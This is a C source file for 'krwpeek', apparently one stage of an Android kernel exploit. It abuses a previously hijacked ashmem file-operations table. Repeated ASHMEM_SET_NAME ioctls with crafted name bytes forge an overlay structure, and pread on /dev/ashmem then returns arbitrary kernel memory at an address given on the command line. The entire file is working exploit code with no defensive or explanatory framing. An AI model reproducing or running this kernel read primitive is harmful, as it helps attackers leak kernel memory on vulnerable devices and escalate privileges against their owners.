/*
 * krwpeek - read kernel memory via the hijacked ashmem fops (configfs_buffer overlay)
 * usage: krwpeek <addr-hex> [len]
 */
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>

typedef uint32_t u32;
typedef uint8_t u8;

#define ASHMEM_SET_NAME 0x41007701u

static int g_fd = -1;
static u8 g_img[0x40];

static void img_set(u32 page)
{
    memset(g_img, 0, sizeof(g_img));
    *(u32 *)(g_img + 0x10) = page;
    *(u32 *)(g_img + 0x18) = 1;
}

static void blob_commit(void)
{
    char name[256];
    int i, j;
    memset(name, 0x41, sizeof(name));
    for (i = 0; i < 0x35; i++)
        name[i] = g_img[0x0b + i] ? (char)g_img[0x0b + i] : 1;
    name[0x35] = 0;
    ioctl(g_fd, ASHMEM_SET_NAME, name);
    for (i = 0x35; i >= 1; i--) {
        if (g_img[0x0b + i - 1] == 0) {
            memset(name, 0x41, sizeof(name));
            for (j = 0; j < i - 1; j++)
                name[j] = g_img[0x0b + j] ? (char)g_img[0x0b + j] : 1;
            name[i - 1] = 0;
            ioctl(g_fd, ASHMEM_SET_NAME, name);
        }
    }
}

static int krw_read(u32 addr, void *buf, u32 len)
{
    u8 *o = (u8 *)buf;
    u32 done = 0;
    while (done < len) {
        u32 chunk = len - done;
        if (chunk > 0xff) chunk = 0xff;
        img_set(addr + done);
        blob_commit();
        errno = 0;
        ssize_t n = pread(g_fd, o + done, chunk, 0);
        if (n <= 0) {
            fprintf(stderr, "pread fail addr=%08x n=%zd errno=%d\n", addr + done, n, errno);
            return -1;
        }
        done += (u32)n;
    }
    return 0;
}

int main(int argc, char **argv)
{
    u32 addr;
    int len, i;
    u8 buf[256];
    if (argc < 2) { printf("usage: %s <addr-hex> [len]\n", argv[0]); return 1; }
    addr = (u32)strtoul(argv[1], NULL, 16);
    len = argc > 2 ? (int)strtoul(argv[2], NULL, 0) : 4;
    if (len <= 0 || len > 256) len = 4;
    g_fd = open("/dev/ashmem", O_RDWR);
    if (g_fd < 0) { perror("open ashmem"); return 2; }
    if (krw_read(addr, buf, (u32)len) != 0) return 3;
    for (i = 0; i < len; i += 4) {
        u32 v = 0;
        int n = (len - i >= 4) ? 4 : (len - i);
        memcpy(&v, buf + i, n);
        printf("%08x: %08x\n", addr + i, v);
    }
    close(g_fd);
    return 0;
}
